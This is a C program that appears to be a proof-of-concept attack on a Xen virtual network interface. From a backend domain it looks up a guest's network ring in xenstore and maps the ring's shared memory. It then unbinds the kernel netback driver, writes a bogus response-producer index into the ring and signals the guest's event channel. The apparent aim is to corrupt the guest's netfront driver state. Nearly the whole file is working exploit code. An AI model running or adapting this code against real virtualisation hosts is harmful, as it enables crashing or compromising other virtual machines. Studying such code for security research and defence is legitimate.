#define _GNU_SOURCE
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

struct ioctl_gntdev_grant_ref { uint32_t domid; uint32_t ref; };
struct ioctl_gntdev_map_grant_ref {
    uint32_t count; uint32_t pad; uint64_t index;
    struct ioctl_gntdev_grant_ref refs[1];
};
#define IOCTL_GNTDEV_MAP_GRANT_REF _IOC(_IOC_NONE, 0x47, 0, sizeof(struct ioctl_gntdev_map_grant_ref))
struct ioctl_evtchn_bind_interdomain { unsigned int remote_domain, remote_port; };
struct ioctl_evtchn_notify { unsigned int port; };
#define IOCTL_EVTCHN_BIND_INTERDOMAIN _IOC(_IOC_NONE, 0x45, 1, sizeof(struct ioctl_evtchn_bind_interdomain))
#define IOCTL_EVTCHN_NOTIFY _IOC(_IOC_NONE, 0x45, 4, sizeof(struct ioctl_evtchn_notify))

static int xs_read(const char *path, char *buf, size_t sz) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "xenstore-read %s 2>/dev/null", path);
    FILE *fp = popen(cmd, "r");
    if (!fp || !fgets(buf, (int)sz, fp)) { if (fp) pclose(fp); return -1; }
    if (pclose(fp) != 0) return -1;
    size_t n = strlen(buf);
    while (n > 0 && (buf[n-1] == 10 || buf[n-1] == 13)) buf[--n] = 0;
    return 0;
}

int main(int argc, char **argv) {
    if (argc < 2) return 2;
    uint32_t fw_domid = (uint32_t)strtoul(argv[1], NULL, 0);
    uint32_t bogus = (argc >= 3) ? (uint32_t)strtoul(argv[2], NULL, 0) : 0xfffffff0U;
    char key[320], fe[256], buf[64];
    snprintf(key, sizeof(key), "backend/vif/%u/0/frontend", fw_domid);
    if (xs_read(key, fe, sizeof(fe)) < 0) { fprintf(stderr, "no frontend\n"); return 1; }
    snprintf(key, sizeof(key), "%s/rx-ring-ref", fe);
    if (xs_read(key, buf, sizeof(buf)) < 0) { fprintf(stderr, "no rx-ring-ref\n"); return 1; }
    uint32_t rx_ref = (uint32_t)strtoul(buf, NULL, 10);
    snprintf(key, sizeof(key), "%s/event-channel", fe);
    if (xs_read(key, buf, sizeof(buf)) < 0) { fprintf(stderr, "no evtchn\n"); return 1; }
    uint32_t rport = (uint32_t)strtoul(buf, NULL, 10);

    int dfd = open("/dev/xen/gntdev", O_RDWR);
    if (dfd < 0) { perror("open gntdev"); return 1; }
    struct ioctl_gntdev_map_grant_ref mreq;
    memset(&mreq, 0, sizeof(mreq));
    mreq.count = 1; mreq.refs[0].domid = fw_domid; mreq.refs[0].ref = rx_ref;
    if (ioctl(dfd, IOCTL_GNTDEV_MAP_GRANT_REF, &mreq) < 0) { perror("MAP_GRANT_REF"); return 1; }
    volatile uint32_t *rx_ring = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, dfd, (off_t)mreq.index);
    if (rx_ring == MAP_FAILED) { perror("mmap"); return 1; }

    /* Unbind kernel xen-netback from this vif right before mutating rsp_prod and send UDP packet or bind evtchn */
    char unbind_cmd[256];
    snprintf(unbind_cmd, sizeof(unbind_cmd), "echo vif-%u-0 > /sys/bus/xen-backend/drivers/vif/unbind 2>/dev/null || true", fw_domid);
    int ign = system(unbind_cmd);
    (void)ign;
    usleep(300000);

    int efd = open("/dev/xen/evtchn", O_RDWR);
    struct ioctl_evtchn_bind_interdomain breq = { .remote_domain = fw_domid, .remote_port = rport };
    int lport = (efd >= 0) ? ioctl(efd, IOCTL_EVTCHN_BIND_INTERDOMAIN, &breq) : -1;

    uint32_t old_req = rx_ring[0], old_rsp = rx_ring[2];
    __sync_synchronize();
    rx_ring[2] = bogus;
    __sync_synchronize();
    if (lport >= 0) {
        struct ioctl_evtchn_notify nreq = { .port = (unsigned int)lport };
        ioctl(efd, IOCTL_EVTCHN_NOTIFY, &nreq);
    }
    printf("[smr46-netback] fw_domid=%u rx_ref=%u prev(req=%u,rsp=%u) -> injected rsp_prod=0x%x (lport=%d)\n",
           fw_domid, rx_ref, old_req, old_rsp, bogus, lport);
    fflush(stdout);
    sleep(3);
    return 0;
}
